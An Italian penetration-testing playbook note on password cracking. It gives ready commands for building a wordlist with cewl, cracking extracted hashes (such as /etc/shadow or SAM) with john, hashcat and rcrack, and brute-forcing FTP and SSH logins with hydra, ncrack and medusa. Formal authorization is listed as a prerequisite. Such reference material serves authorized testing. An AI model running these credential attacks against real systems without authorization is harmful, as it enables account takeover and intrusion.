---
tags: [playbook, cybersec, exploitation]
prerequisites: [Hash estratti (es. /etc/shadow, SAM, MD5) o servizio di rete esposto, Wordlist]
date: 2026-12-14
---

# 🎯 Cracking Password Offline e Brute-Force Online

## 📋 Obiettivo e Prerequisiti
- **Scopo:** Generare una wordlist mirata al target, violare hash crittografici offline oppure eseguire attacchi a dizionario online contro servizi di rete.
- **Prerequisiti:** Autorizzazione formale nelle RoE; hash estratti per modalità offline o porta di servizio raggiungibile per modalità online.

## 🔄 Flusso Operativo Passo-Passo

### Fase 1: Generazione Wordlist Contestualizzata
* **Strumento:** [[cewl]]
* **Azione:**
  ```bash
  cewl -d 2 -m 5 -w words.txt https://example.org
  ```
* **Risultato atteso:** Creazione di `words.txt` con termini estratti dal sito aziendale (integrabile con `rockyou.txt`).

### Fase 2: Cracking Offline (CPU / GPU / Rainbow Tables)
* **Strumento:** [[john]] · [[hashcat]] · [[rcrack]]
* **Azione:**
  ```bash
  john --wordlist words.txt hashes.txt
  hashcat -m 0 -a 0 -o cracked.txt hashes.txt words.txt
  ./rcrack /path/to/tables -l hashes.txt
  ```
* **Risultato atteso:** Recupero delle password in chiaro dagli hash.

### Fase 3: Brute-Force Online su Servizi di Rete
* **Strumento:** [[hydra]] · [[ncrack]] · [[medusa]] · [[patator]]
* **Azione:**
  ```bash
  hydra -L users.txt -P words.txt ftp://<IP>
  ncrack -p 22 --user <user> -P words.txt <IP>
  medusa -u <user> -P words.txt -h <IP> -M ssh
  ```
* **Risultato atteso:** Identificazione di coppie `username:password` valide sul servizio target.

## 🔗 Riferimenti

- **Tool utilizzati:** [[cewl]] · [[john]] · [[hashcat]] · [[rcrack]] · [[hydra]] · [[ncrack]] · [[medusa]] · [[patator]]
- **Teoria sottostante:** [[attacchi-alle-credenziali-e-exploit-chaining]]
